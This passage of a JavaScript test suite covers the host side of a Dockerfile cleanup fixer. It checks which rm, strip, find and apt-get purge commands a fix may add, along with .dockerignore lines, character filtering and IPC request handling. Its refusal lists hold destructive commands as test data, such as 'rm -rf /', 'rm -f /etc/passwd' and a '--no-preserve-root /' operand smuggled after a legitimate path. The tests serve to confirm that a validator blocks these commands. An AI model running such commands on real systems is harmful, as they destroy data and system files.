    'rm -rf /root/.cache/pnpm /root/.local/share/pnpm/store', 'rm -rf /go/pkg/mod/cache/download /usr/local/share/.cache/yarn',
    'rm -rf /srv/app/.git /opt/x.git /.git /src/a/.svn /src/b/.hg /src/c/.bzr',
    "rm -rf '/home/a b/.npm'", 'rm -f /opt/data.tar.gz', "rm -f /tmp/a.tgz '/tmp/it'\\''s.tgz'", "rm -f '/x/[a]?.tgz'",
    'strip /usr/bin/sq /usr/lib/x86_64-linux-gnu/libasan.so.8.0.0', "strip '/opt/a b/bin'", 'strip /app', 'strip /usr/local/bin/x',
    'find /usr/local/lib/python3.13 -name __pycache__ -type d -prune -exec rm -rf {} +',
    "find '/usr/local/lib/python3.12' -name __pycache__ -type d -prune -exec rm -rf {} +",
    'find /usr/local -name __pycache__ -type d -prune -exec rm -rf {} +',
    // The packages the RUN's own apt-get install names, as engine/shell-words.js reduces them (no :arch).
    'apt-get purge -y --auto-remove make libc6-dev', 'apt-get purge -y --auto-remove curl',
    // remove-docs: what one RUN added below a documentation directory.
    'rm -rf /usr/share/locale/* /usr/share/doc/x /usr/share/man/man1/x.1.gz /usr/share/man/man8', "rm -rf '/usr/share/doc/a b'",
  ];
  for (const command of accepted) assert.equal(cleaned(command), null, command);
  const refused = [
    // Not a cache, emptied directory, metadata or archive the rules remove: system directories and anything else.
    'rm -rf /usr', 'rm -rf /etc', 'rm -rf /root', 'rm -rf /var/lib/dpkg', 'rm -rf /bin', 'rm -rf /lib', 'rm -rf /home',
    'rm -rf /opq', 'rm -rf /var/lib/apt/lists', 'rm -rf /usr/share/doc', 'rm -rf /root/.cache', 'rm -rf /root/.npmrc',
    'rm -rf /var/lib/apt/lists/* /etc', 'rm -rf /etc/x/.npm', 'rm -rf /etc/.git', 'rm -rf /var/lib/dpkg/.cache/pip', 'rm -rf /lib/modules/.git',
    'rm -rf /tmp/app', 'rm -rf /var/tmp/pip-1', 'rm -rf /usr/share/docs/x', 'rm -rf /usr/share/doc/../../etc', 'rm -rf /usr/share/doc/./x',
    'rm -rf /usr/share/man/x/*', 'rm -rf /usr/sharedoc/x', 'rm -rf /usr/share/doc/x/', 'rm -rf /usr/share/doc //', 'rm -rf /tmp/pip-1/x', 'rm -rf /opt/.github', 'rm -rf /srv/.git/objects',
    // rm -f only of an archive an unpacker of this RUN names.
    'rm -f /usr/bin/sudo', 'rm -f /opt/other.tar.gz', 'rm -f /opt/data.tar', 'rm -f /etc/passwd', 'rm -f /root/.cache/pip',
    'rm -rf /opt/data.tar.gz', 'rm -f /var/lib/apt/lists/*', 'rm -fr /root/.npm', 'rm -r /root/.npm',
    // strip only of files: no system directory, nothing junk.js never looks at.
    'strip /usr', 'strip /usr/bin', 'strip /lib', 'strip /etc/x', 'strip /lib/modules/6/x.ko', 'strip /usr/lib/locale/x',
    'find /etc/python -name __pycache__ -type d -prune -exec rm -rf {} +',
    // purge only what this RUN installs.
    'apt-get purge -y --auto-remove bash', 'apt-get purge -y --auto-remove libc6', 'apt-get purge -y --auto-remove make make',
    'apt-get purge -y --auto-remove libc6-dev:amd64', 'apt-get purge -y --auto-remove make bash',
    'rm -rf /', 'rm -rf /*', 'rm -rf /x/*', 'rm -rf /usr/*', 'rm -rf /usr/share/*', 'rm -rf /var/lib/apt/*', 'rm -rf /tmp/*',
    'rm -rf //', 'rm -rf /.', 'rm -rf /..', 'rm -rf /x/..', 'rm -rf /x/../..', 'rm -rf /x//y', 'rm -rf /x/', "rm -rf '/'", "rm -rf '/'*",
    'rm -rf /var/lib/apt/lists/*/x', 'rm -rf /var/lib/apt/lists/**', 'rm -rf /var/lib/apt/lists*', 'rm -rf /var/lib/apt/lists/a*',
    "rm -rf '/var/lib/apt'/lists/* /*", 'rm -rf /var/lib/apt/lists/* x', 'rm -rf -x /a', 'rm -rf /var/lib/apt/lists/* --no-preserve-root /',
    'strip /', 'strip /usr/bin/*', 'find / -name __pycache__ -type d -prune -exec rm -rf {} +',
    'find /usr -name __pycache__ -type d -prune -exec rm -rf {} +',
    'find /usr/local/lib /etc -name __pycache__ -type d -prune -exec rm -rf {} +',
  ];
  for (const command of refused) assert.ok(cleaned(command) !== null, command);
});

/** The quoted strings of the JavaScript array literal right after `prefix` in `source`. */
function listAfter(source, prefix) {
  const at = source.indexOf(prefix);
  assert.ok(at >= 0, prefix);
  const list = /^\[([^\]]*)\]/.exec(source.slice(at + prefix.length));
  assert.ok(list, `${prefix} is followed by a list`);
  return [...list[1].matchAll(/'([^']*)'/g)].map((m) => m[1]);
}

test('host: the cleanup operands are those of engine/rules.js and engine/junk.js', async (t) => {
  if (!isNode) t.skip('Node only');
  const { NEVER_JUNK, TMP_CACHES, VCS_DIRS, IGNORE_LINES, ARCHIVE_SUFFIXES, UNPACKERS, PACKAGE_LOGS } = await host();
  const rules = await readText('engine/rules.js');
  const junk = await readText('engine/junk.js');
  assert.deepEqual([...NEVER_JUNK], listAfter(junk, 'const NEVER = pathMatcher('));
  for (const category of Object.keys(TMP_CACHES)) {
    const rows = listAfter(junk, `'${category}': pathMatcher(`).filter((p) => p.startsWith('tmp/')).map((p) => p.replace(/\/\*\*$/, ''));
    assert.deepEqual([...TMP_CACHES[category]].sort(), rows.sort(), category);
  }
  // No other category's cache is taken by cacheRoots: pip-no-cache-dir and cache-mount call it, for these three.
  assert.deepEqual([...rules.matchAll(/junkIn\(layer, \[([^\]]*)\]\);\n(?:.*\n){1,4}?.*cacheRoots/g)].flatMap((m) => [...m[1].matchAll(/'([^']*)'/g)].map((x) => x[1])).sort(),
    Object.keys(TMP_CACHES).sort());
  assert.ok(rules.includes("/^((?:var\\/)?tmp\\/[^/]+)\\//.exec(p)"), 'cacheRoots takes the directory under /tmp');
  assert.deepEqual(listAfter(junk, "'source-archives': pathMatcher(").map((p) => p.replace(/^\*\*\/\*/, '')), [...ARCHIVE_SUFFIXES]);
  assert.deepEqual([...UNPACKERS], listAfter(rules, 'const UNPACKERS = new Set('));
  assert.ok(rules.includes('words.has(`/${p}`)'), 'remove-archive removes what an unpacker names');
  assert.deepEqual([...VCS_DIRS], listAfter(rules, 'const kinds = '));
  assert.ok(rules.includes(String.raw`/^(.*?\/?\.(?:git|svn|hg|bzr))(?:\/|$)/`), 'the metadata directories a RUN removes');
  assert.ok(rules.includes("ops = [{ op: 'dockerignore', lines: kinds.map((k) => `**/${k}`) }]"));
  assert.equal(rules.split("op: 'dockerignore'").length, 2, 'one rule adds to .dockerignore');
  assert.deepEqual([...IGNORE_LINES], VCS_DIRS.map((k) => `**/${k}`));
  assert.ok(rules.includes('const dpkg = named.filter((n) => n.startsWith(\'dpkg:\')).map((n) => n.slice(5));')
    && rules.includes('.flatMap((ic) => ic.named.filter('), 'remove-compilers purges what the RUN installs');
  assert.deepEqual(Object.fromEntries(Object.entries(PACKAGE_LOGS).map(([k, re]) => [k, String(re)])),
    Object.fromEntries([.../const PACKAGE_LOGS = \{([^}]*)\}/.exec(rules)[1].matchAll(/(\w+): (\/.*\/),/g)].map((m) => [m[1], m[2]])));
  assert.ok(rules.includes('command: `rm -rf ${paths.map((p) => quote(`/${p}`)).join(\' \')}`'), 'the logs are removed by name');
  // Every cleanup command the rules write, up to its operands: a new one must be checked in cli/host.mjs as well.
  const written = [...new Set([...rules.matchAll(/[`'](rm -r?f [^\n(`']*|strip [^\n(`']*|find [^\n(`']*|apt-get (?:purge|clean)[^\n(`']*)/g)].map((m) => m[1]))];
  assert.deepEqual(written.sort(), ['apt-get clean', 'apt-get purge -y --auto-remove ${dpkg.join', 'find ${quote', 'rm -f ${named.sort',
    'rm -rf ${removal.paths.join', 'rm -rf ${dirs.map', 'rm -rf ${paths.map', 'rm -rf ${roots.map', 'rm -rf /var/lib/apt/lists/*', 'strip ${paths.map'].sort());
});

test('host: a .dockerignore gains only the patterns a fix adds', async (t) => {
  if (!isNode) t.skip('Node only');
  const { ignoreRefusal, IGNORE_LINES } = await host();
  assert.equal(ignoreRefusal('', `${IGNORE_LINES.join('\n')}\n`), null);
  assert.equal(ignoreRefusal('a\r\n', 'a\r\n**/.hg\r\n**/.bzr\r\n'), null);
  // Lines that leave out everything, or what the build needs, or bring back in what the file leaves out.
  for (const line of ['*', '**', '/*', '**/*', '.', '/', './', '*/', '**/', 'node_modules', '.git', '**/.git/', ' **/.git', '**/.git ',
    '**/.git\t', '**/.GIT', '**/.github', '!.env', '\u0085!.env', '﻿!.env', ' !.env', ' !.env', '\u0080**/.git', '**/.git\u0085',
    '#**/.git', '**/.git\\']) {
    assert.ok(ignoreRefusal('.env\n', `.env\n${line}\n`) !== null, JSON.stringify(line));
  }
  assert.ok(ignoreRefusal('', '**/.git\n**/.git\n') !== null, 'a line twice');
});

test('host: a fix adds no character that is not printable ASCII', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal } = await host();
  const original = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl\n';
  const fixed = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl \\\n && rm -rf /var/lib/apt/lists/*\n';
  assert.equal(fixRefusal(original, fixed), null);
  for (const c of ['﻿', '\u0085', ' ', ' ', ' ', '\u0080', '\u009f', '​', '　', 'а']) {
    for (const text of [fixed.replace('RUN', `${c}RUN`), fixed.replace('&& rm', `&&${c}rm`), fixed.replace('curl \\', `curl${c} \\`),
      fixed.replace('lists/*', `lists/*${c}`), fixed.replace('update &&', `update${c}&&`), `${fixed}${c}\n`]) {
      assert.ok(fixRefusal(original, text) !== null, JSON.stringify(text));
    }
  }
  // A word the Dockerfile has as it is stays as it was, also on a line a fix changes.
  const accented = 'FROM debian:12\nRUN apt-get update && apt-get install -y curl && echo café\n';
  assert.equal(fixRefusal(accented, accented.replace('café\n', 'café \\\n && rm -rf /var/lib/apt/lists/*\n')), null);
  assert.ok(fixRefusal(accented, accented.replace('café\n', 'café  \\\n && rm -rf /var/lib/apt/lists/*\n')) !== null);
});

test('host: a fix that changes nothing is accepted as it is, even with no instruction', async (t) => {
  if (!isNode) t.skip('Node only');
  const { fixRefusal, localHost } = await host();
  for (const text of [DOCKERFILE, '', '\n', '# only a comment\n', '# syntax=docker/dockerfile:1\n']) assert.equal(fixRefusal(text, text), null, JSON.stringify(text));
  assert.ok(fixRefusal('', 'FROM x\n') !== null);
  assert.ok(fixRefusal('# a\n', '# b\n') !== null);
  const { readFileSync } = await import('node:fs');
  const d = await planIn({ dockerfile: '﻿# nothing here\r\n' });
  try {
    await localHost(d.plan).write('fix', '﻿# nothing here\r\n');
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), '﻿# nothing here\r\n');
  } finally {
    await d.remove();
  }
});

test('host: each output is written once a run, and the job summary stays within its limit', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, SUMMARY_LIMIT } = await host();
  const { readFileSync, statSync } = await import('node:fs');
  const d = await planIn();
  try {
    const h = localHost(d.plan);
    await h.write('json', '{}');
    await assert.rejects(h.write('json', '{"a":1}'), { message: /second time/ });
    assert.equal(readFileSync(d.path('r.json'), 'utf8'), '{}');
    // A refused first write uses up its kind too.
    await assert.rejects(h.write('fix', 'FROM evil\n'), { message: /refused/ });
    await assert.rejects(h.write('fix', fixedDockerfile()), { message: /second time/ });
    assert.equal(readFileSync(d.path('Dockerfile'), 'utf8'), DOCKERFILE);
    await assert.rejects(h.write('other', ''), { message: /not an output kind/ });
  } finally {
    await d.remove();
  }
  const s = await planIn({ markdownAppend: true });
  try {
    const h = localHost(s.plan);
    const chunk = 'a'.repeat(SUMMARY_LIMIT - 1) + '\n';
    await h.write('markdown', chunk);
    for (let i = 0; i < 4; i++) await assert.rejects(h.write('markdown', chunk), { message: /refused/ });
    assert.equal(statSync(s.path('r.md')).size, SUMMARY_LIMIT);
  } finally {
    await s.remove();
  }
});

test('host: a request whose operation is not a string is refused', async (t) => {
  if (!isNode) t.skip('Node only');
  const { localHost, serve } = await host();
  const { EventEmitter } = await import('node:events');
  const d = await planIn();
  try {
    const child = new EventEmitter();
    const replies = [];
    Object.assign(child, { connected: true, send: (m, cb) => { replies.push(m); cb(); } });
    serve(child, localHost(d.plan));
    const named = { toString: () => 'write' };
    child.emit('message', { id: 1, op: named, args: ['json', '{}'] });
    child.emit('message', { id: 2, op: ['write'], args: ['json', '{}'] });
    child.emit('message', { id: 3, op: 'write', args: [['json'], '{}'] });
    child.emit('message', { id: 4, op: 'write', args: [{ toString: () => 'json' }, '{}'] });
    child.emit('message', { id: 5, op: '__proto__', args: [] });
    child.emit('message', null);
    for (let i = 0; i < 20 && replies.length < 6; i++) await new Promise((r) => setTimeout(r, 10));
    assert.equal(replies.length, 6);
    for (const r of replies) assert.deepEqual([r.ok, r.message], [false, 'request refused'], JSON.stringify(r));
    const { existsSync } = await import('node:fs');
    assert.ok(!existsSync(d.path('r.json')));
  } finally {
    await d.remove();
  }
});
